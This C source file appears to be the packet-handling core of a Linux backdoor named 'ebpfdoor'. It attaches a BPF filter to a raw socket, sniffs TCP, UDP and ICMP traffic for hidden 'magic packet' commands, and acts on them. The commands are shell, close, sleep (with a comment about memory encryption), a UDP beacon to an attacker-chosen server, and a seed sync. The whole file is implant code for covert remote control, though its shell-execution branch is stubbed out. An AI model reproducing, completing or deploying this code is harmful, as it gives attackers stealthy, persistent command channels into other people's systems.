#include "ebpfdoor.h"
#include "handle.h"
#include "stealth.h"
#include "magic.h"

#include <stdlib.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <linux/filter.h>
#include <arpa/inet.h>
#include <linux/ip.h>
#include <linux/ipv6.h>
#include <linux/tcp.h>
#include <linux/udp.h>
#include <linux/icmp.h>
#include <linux/icmpv6.h>
#include <linux/if_ether.h>
#include <unistd.h>
#include <string.h>

/*
 * tcpdump -dd 'tcp or udp or icmp or icmp6'
 */

void bpf_handle() {
    struct sock_fprog filter;
    struct sock_filter bpf[] = {
        { 0x28, 0,  0,  0x0000000c },
        { 0x15, 0,  4,  0x00000800 },
        { 0x30, 0,  0,  0x00000017 },
        { 0x15, 10, 0,  0x00000006 },
        { 0x15, 9,  0,  0x00000011 },
        { 0x15, 8,  9,  0x00000001 },
        { 0x15, 0,  8,  0x000086dd },
        { 0x30, 0,  0,  0x00000014 },
        { 0x15, 5,  0,  0x00000006 },
        { 0x15, 0,  2,  0x0000002c },
        { 0x30, 0,  0,  0x00000036 },
        { 0x15, 2,  0,  0x00000006 },
        { 0x15, 1,  0,  0x00000011 },
        { 0x15, 0,  1,  0x0000003a },
        { 0x6,  0,  0,  0x00040000 },
        { 0x6,  0,  0,  0x00000000 },
    };

    filter.len = sizeof(bpf) / sizeof(bpf[0]);
    filter.filter = bpf;

    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (sock < 1) {
        return;
    }

    if (setsockopt(sock, SOL_SOCKET, SO_ATTACH_FILTER, &filter, sizeof(filter)) < 0) {
        close(sock);
        return;
    }

    while (1) {
        unsigned char buffer[4096];
        memset(buffer, 0, sizeof(buffer));
        ssize_t n = recvfrom(sock, buffer, sizeof(buffer), 0x0, NULL, NULL);

        if (n <= (ssize_t)(sizeof(struct ethhdr))) { continue; }

        struct ethhdr* eth = (struct ethhdr*)buffer;
        struct iphdr* ipv4 = NULL;
        struct ipv6hdr* ipv6 = NULL;

        struct tcphdr* tcp = NULL;
        struct udphdr* udp = NULL;
        struct icmphdr* icmpv4 = NULL;
        struct icmp6hdr* icmpv6 = NULL;

        struct magic_packet* mp = NULL;

        switch (ntohs(eth->h_proto)) {
            case ETH_P_IP: {
                // IPv4

                ipv4 = (struct iphdr*)(buffer + sizeof(struct ethhdr));
                if (n <= (ssize_t)(
                    sizeof(struct ethhdr)
                    +sizeof(struct iphdr)
                )) { continue; }

                if (ipv4->version != 4) { continue; }
                if (ipv4->ihl < 5) { continue; }

                size_t ipv4_len = (size_t)(n - sizeof(struct ethhdr));
                size_t header_len = ipv4->ihl * 4;
                size_t total_len = ntohs(ipv4->tot_len);

                if (ipv4_len < header_len) { continue; }
                if (total_len < header_len) { continue; }
                if (ipv4_len < total_len) { continue; }

                switch (ipv4->protocol) {
                    case IPPROTO_TCP: {
                        tcp = (struct tcphdr*)((char*)ipv4 + (ipv4->ihl*4));
                        if (n <= (ssize_t)(
                            sizeof(struct ethhdr)
                            +sizeof(struct iphdr)
                            +sizeof(struct tcphdr)
                        )) { continue; }
                        mp = (struct magic_packet*)((char*)tcp + tcp->doff*4);
                        break;
                    }
                    case IPPROTO_UDP: {
                        udp = (struct udphdr*)((char*)ipv4 + (ipv4->ihl*4));
                        if (n <= (ssize_t)(
                            sizeof(struct ethhdr)
                            +sizeof(struct iphdr)
                            +sizeof(struct udphdr)
                        )) { continue; }
                        mp = (struct magic_packet*)((char*)udp + sizeof(struct udphdr));
                        break;
                    }
                    case IPPROTO_ICMP: {
                        icmpv4 = (struct icmphdr*)((char*)ipv4 + (ipv4->ihl*4));
                        if (n <= (ssize_t)(
                            sizeof(struct ethhdr)
                            +sizeof(struct iphdr)
                            +sizeof(struct icmphdr)
                        )) { continue; }
                        mp = (struct magic_packet*)((char*)icmpv4 + sizeof(struct icmphdr));
                        break;
                    }
                    default: continue;
                }

                break;
            }
            case ETH_P_IPV6: {
                // IPv6

                ipv6 = (struct ipv6hdr*)(buffer + sizeof(struct ethhdr));
                if (n <= (ssize_t)(
                    sizeof(struct ethhdr)
                    +sizeof(struct ipv6hdr)
                )) { continue; }

                if (ipv6->version != 6) { continue; }
                if ((size_t)ntohs(ipv6->payload_len) > (size_t)(
                    n
                    -sizeof(struct ethhdr)
                    -sizeof(struct ipv6hdr)
                )) { continue; }
                
                switch (ipv6->nexthdr) {
                    case IPPROTO_TCP: {
                        tcp = (struct tcphdr*)((char*)ipv6 + sizeof(struct ipv6hdr));
                        if (n <= (ssize_t)(
                            sizeof(struct ethhdr)
                            +sizeof(struct ipv6hdr)
                            +sizeof(struct tcphdr)
                        )) { continue; }
                        mp = (struct magic_packet*)((char*)tcp + tcp->doff*4);
                        break;
                    }
                    case IPPROTO_UDP: {
                        udp = (struct udphdr*)((char*)ipv6 + sizeof(struct ipv6hdr));
                        if (n <= (ssize_t)(
                            sizeof(struct ethhdr)
                            +sizeof(struct ipv6hdr)
                            +sizeof(struct udphdr)
                        )) { continue; }
                        mp = (struct magic_packet*)((char*)udp + sizeof(struct udphdr));
                        break;
                    }
                    case IPPROTO_ICMPV6: {
                        icmpv6 = (struct icmp6hdr*)((char*)ipv6 + sizeof(struct ipv6hdr));
                        if (n <= (ssize_t)(
                            sizeof(struct ethhdr)
                            +sizeof(struct ipv6hdr)
                            +sizeof(struct icmp6hdr)
                        )) { continue; }
                        mp = (struct magic_packet*)((char*)icmpv6 + sizeof(struct icmp6hdr));
                        break;
                    }
                    default: continue;
                }

                break;
            }
            default: continue;
        }

        if (ipv4 == NULL && ipv6 == NULL) { continue; }
        if (
            tcp == NULL &&
            udp == NULL &&
            icmpv4 == NULL &&
            icmpv6 == NULL
        ) { continue; }

        if (mp == NULL) { continue; }
        
        if (mp) {
            switch (mp->cmd) {
                case SHELL: {
                    pid_t pid = fork();
                    if (pid < 0) { continue; }
                    if (pid != 0) {
                        // Parent Process Block
                        waitpid(pid, NULL, WNOHANG);
                    } else {
                        char* cmd = (char*)mp->param_6;
                        size_t cmd_size = (size_t)mp->param_4;

                        exit(0);
                    }
                    break;
                }
                case CLOSE: {
                    exit(0);
                }
                case SLEEP: {
                    int duration = (int)mp->param_1;
                    // sleep with stack/heap encryption
                    sleep(duration);
                    break;
                }
                case ALIVE: {
                    pid_t pid = fork();
                    if (pid < 0) { continue; }
                    if (pid != 0) {
                        // Parent Process Block
                        waitpid(pid, NULL, WNOHANG);
                    } else {
                        in_addr_t server    = (in_addr_t)mp->param_4;
                        in_port_t port      = (in_port_t)mp->param_3;

                        struct sockaddr_in remote;
                        int sock;
                        int s_len;

                        bzero(&remote, sizeof(remote));
                        if ((sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP)) < -1) {
                            continue;
                        }
                        remote.sin_family       = AF_INET;
                        remote.sin_port         = port;
                        remote.sin_addr.s_addr  = server;

                        if ((s_len = sendto(sock, "1", 1, 0, (struct sockaddr*)&remote, sizeof(struct sockaddr))) < 0) {
                            close(sock);
                            continue;
                        }
                        close(sock);
                        exit(0);
                    }
                    break;
                }
                case SYNCR: {
                    unsigned int seed = (unsigned int)mp->param_2;
                    srand(seed);
                }
            }
        }
    }
    
    close(sock);
}